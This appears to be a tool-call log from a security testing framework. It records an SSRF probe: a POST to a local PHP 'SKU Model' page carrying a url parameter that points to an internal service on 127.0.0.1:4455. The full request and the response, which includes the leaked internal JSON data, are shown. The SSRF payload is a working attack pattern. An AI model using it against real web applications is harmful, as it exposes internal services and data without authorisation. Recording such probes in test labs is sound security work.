# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Task**: 1-3-1
- **Identifier**: ssrf_probe_sku_transfer
- **Call ID**: 3KujvdaycaqESTj7bcTsshWMEp1

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
https: auto
method: POST
post-params: url=http://127.0.0.1:4455/sku_transfer
redirect-times: 0
show-request: "yes"
timeout: 10
url: http://127.0.0.1:8081/sku_url.php
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] mode: URL (POST http://127.0.0.1:8081/sku_url.php)
[info] request packet (298 bytes):
POST /sku_url.php HTTP/1.1
Host: 127.0.0.1:8081
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Content-Length: 48
Content-Type: application/x-www-form-urlencoded

url=http%3A%2F%2F127.0.0.1%3A4455%2Fsku_transfer
[info] remote 127.0.0.1:8081 is open
[info] dns: 173ns, connect: 167.501µs, server: 17.453004ms, total: 17.950385ms
[info] response: HTTP/1.1 200 OK (body size: 795)
[info] request packet [size:298] saved to /home/djx/yakit-projects/temp/http-request-2977705173.txt
[info] response packet [size:993] saved to /home/djx/yakit-projects/temp/http-response-1483204205.txt
[info] response packet (993 bytes):
HTTP/1.1 200 OK
Date: Tue, 15 Dec 2026 12:56:18 GMT
Server: Apache/2.4.56 (Debian)
X-Powered-By: PHP/8.0.30
Vary: Accept-Encoding
Content-Type: text/html; charset=UTF-8
Content-Length: 795

<!DOCTYPE html>
<html>
<head>
    <title>SKU Model</title>
</head>
<body>
    <h1>SKU Model</h1>
    
    <form method="post" action="">
        <label for="url">Enter URL:</label>
        <input type="text" id="url" name="url" value="http://127.0.0.1:4455/sku_transfer" size="100">
        <input type="submit" value="Fetch SKU Model">
    </form>
    <p>Your IP address: 172.19.0.1</p>
    <p>SKU model API: 127.0.0.1:4455</p>
<p><a href="index.php">Back</a></p>
            <h2>Fetched SKU Model</h2>
        <div>
            {"status":"success","data":[{"sku":"TRF123","description":"Transferred Item 1","quantity":63},{"sku":"TRF456","description":"Transferred Item 2","quantity":42},{"sku":"TRF789","description":"Transferred Item 3","quantity":97}]}
        </div>
    

</body>
</html>

``````````

## STDERR

(empty)
